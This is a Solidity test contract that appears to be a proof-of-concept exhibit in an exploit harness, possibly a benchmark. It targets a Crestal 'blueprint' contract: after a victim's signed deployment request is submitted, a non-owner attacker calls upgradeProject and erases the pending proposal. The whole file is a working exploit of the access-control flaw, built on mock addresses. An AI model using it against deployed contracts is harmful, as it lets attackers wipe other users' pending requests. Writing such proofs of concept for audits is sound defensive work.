// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";

contract Exploit_579_L03_r1 is ExhibitHarness {
    bytes32 constant PROJECT_ID = bytes32(uint256(0x1234));
    string constant PROPOSAL = "base64Proposal";
    string constant SERVER_URL = "app.crestal.network";

    function exploit() internal override {
        _impact("token_decimals", 18);

        address victim = vm.addr(0xA11CE);
        address relayer = address(0xBEEF);
        address attacker = address(0xBAD);
        _victim(victim);
        _attacker(attacker);
        _protocol(address(blueprint));
        _measureToken(address(mockToken));

        // 1. Victim signs; relayer submits via WithSig path.
        bytes memory sig = _signDeployment();
        vm.prank(relayer);
        blueprint.createProjectIDAndDeploymentRequestWithSig(PROJECT_ID, PROPOSAL, SERVER_URL, sig);

        // Sanity: pending deployment request exists.
        (, , bytes32[] memory idsBefore) = blueprint.getProjectInfo(PROJECT_ID);
        assertEq(idsBefore.length, 1, "no pending request");

        // 2. Non-owner attacker resets the project via upgradeProject.
        bytes memory data = abi.encodeWithSelector(blueprint.upgradeProject.selector, PROJECT_ID);
        bool ok = _bypass("nonOwnerUpgradeProject", address(blueprint), data);
        assertTrue(ok, "bypass failed");

        // 3. Forbidden effect: pending deployment request is erased.
        (, bytes32 proposalIdAfter, bytes32[] memory idsAfter) = blueprint.getProjectInfo(PROJECT_ID);
        assertEq(proposalIdAfter, bytes32(0), "proposal not reset");
        assertEq(idsAfter.length, 0, "deployment request not erased");
    }

    function _signDeployment() private view returns (bytes memory) {
        bytes32 digest = blueprint.getRequestDeploymentDigest(PROJECT_ID, PROPOSAL, SERVER_URL);
        uint256 pk = 0xA11CE;
        (uint8 v, bytes32 r, bytes32 s) = vm.sign(pk, digest);
        return abi.encodePacked(r, s, v);
    }
}
